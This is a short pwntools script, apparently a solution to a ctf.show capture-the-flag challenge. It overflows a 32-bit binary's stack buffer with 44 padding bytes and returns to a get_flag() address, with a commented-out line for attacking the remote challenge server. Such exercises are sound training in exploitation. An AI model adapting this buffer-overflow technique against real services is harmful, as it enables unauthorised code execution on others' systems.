from pwn import *

context(arch='i386', os='linux', log_level='debug')

# 本地调试用 process，打远程时换成 remote(host, port)
p = process('./pwn')
# p = remote('pwn.challenge.ctf.show', 28xxx)

offset = 44
win = 0x08048586  # get_flag()
payload = b'a' * offset + p32(win)

p.sendline(payload)
p.interactive()
